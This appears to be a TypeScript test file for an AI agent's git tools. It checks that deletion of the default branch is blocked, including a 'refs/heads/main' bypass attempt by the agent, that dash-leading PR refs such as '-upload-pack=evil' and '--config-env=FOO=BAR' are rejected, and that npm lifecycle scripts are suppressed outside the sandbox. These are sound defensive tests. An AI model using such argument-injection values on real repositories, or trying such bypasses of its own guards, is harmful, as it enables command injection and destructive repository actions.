      repo: { data: { default_branch: defaultBranch } },
      gitToken: "test-token",
    } as unknown as ToolContext;
  }

  it("blocks deletion of the default branch even with push: enabled", async () => {
    const tool = DeleteBranchTool(makeCtx("main"));
    const result = (await (tool.execute as (p: unknown, ctx: unknown) => Promise<unknown>)(
      { branchName: "main" },
      {} as Parameters<NonNullable<typeof tool.execute>>[1],
    )) as { content: [{ text: string }]; isError?: boolean };
    /* cast: FastMCP execute returns a union of content shapes; these tests
       always return the handleToolError envelope, which matches this shape. */
    expect(result.isError).toBe(true);
    expect(result.content[0].text).toMatch(/default branch/i);
  });

  it("honors the repo's actual default branch name (not just 'main')", async () => {
    const tool = DeleteBranchTool(makeCtx("trunk"));
    const result = (await (tool.execute as (p: unknown, ctx: unknown) => Promise<unknown>)(
      { branchName: "trunk" },
      {} as Parameters<NonNullable<typeof tool.execute>>[1],
    )) as { content: [{ text: string }]; isError?: boolean };
    /* cast: FastMCP execute returns a union of content shapes; these tests
       always return the handleToolError envelope, which matches this shape. */
    expect(result.isError).toBe(true);
    expect(result.content[0].text).toMatch(/default branch 'trunk'/);
  });

  it("still blocks when the agent tries the refs/heads/... bypass", async () => {
    // rejectSpecialRef catches this before the default-branch check, but the
    // test asserts the chain stops it — either error is acceptable, just not
    // a successful delete.
    const tool = DeleteBranchTool(makeCtx("main"));
    const result = (await (tool.execute as (p: unknown, ctx: unknown) => Promise<unknown>)(
      { branchName: "refs/heads/main" },
      {} as Parameters<NonNullable<typeof tool.execute>>[1],
    )) as { content: [{ text: string }]; isError?: boolean };
    /* cast: FastMCP execute returns a union of content shapes; these tests
       always return the handleToolError envelope, which matches this shape. */
    expect(result.isError).toBe(true);
  });
});

describe("git tool security - checkoutPrBranch rejects malicious PR refs", () => {
  // PR head/base ref names are attacker-controlled on forks (PR author picks
  // headRef freely, and baseRef could be a maliciously-named branch on the
  // target repo). they flow into `git fetch origin <ref>` and similar, so a
  // ref starting with '-' would be parsed as a flag, not a refspec.
  // checkoutPrBranch validates them up-front with rejectIfLeadingDash.
  const basePr: PrData = {
    number: 1,
    headSha: "a".repeat(40),
    headRef: "feature",
    headRepoFullName: "user/repo",
    baseRef: "main",
    baseRepoFullName: "user/repo",
    maintainerCanModify: false,
  };
  // checkoutPrBranch validates before any async call, so the params never get
  // dereferenced — a cast is enough to satisfy the type checker.
  const dummyParams = {} as Parameters<typeof checkoutPrBranch>[1];

  it("rejects a leading-dash headRef before any git call", async () => {
    await expect(
      checkoutPrBranch({ ...basePr, headRef: "-upload-pack=evil" }, dummyParams),
    ).rejects.toThrow(/PR head ref.*starts with '-'/);
  });

  it("rejects a leading-dash baseRef before any git call", async () => {
    await expect(
      checkoutPrBranch({ ...basePr, baseRef: "--config-env=FOO=BAR" }, dummyParams),
    ).rejects.toThrow(/PR base ref.*starts with '-'/);
  });
});

describe("dependency install - ignore-scripts logic", () => {
  it("ignoreScripts is true when shell is disabled", async () => {
    expect(await ignoreScriptsFor("disabled")).toBe(true);
  });

  it("ignoreScripts is false when shell is restricted (python still installs there)", async () => {
    expect(await ignoreScriptsFor("restricted")).toBe(false);
  });

  // prep spawns outside the sandbox with the engine's uid, so an npm lifecycle
  // script there could read the engine's environment; only an enabled shell
  // (already unsandboxed) lets them run in prep
  it("npm lifecycle scripts are suppressed unless the shell is enabled", async () => {
    expect(await ignoreNodeScriptsFor("disabled")).toBe(true);
    expect(await ignoreNodeScriptsFor("restricted")).toBe(true);
    expect(await ignoreNodeScriptsFor("enabled")).toBe(false);
  });

  it("ignoreScripts is false when shell is enabled", async () => {
    expect(await ignoreScriptsFor("enabled")).toBe(false);
  });
});
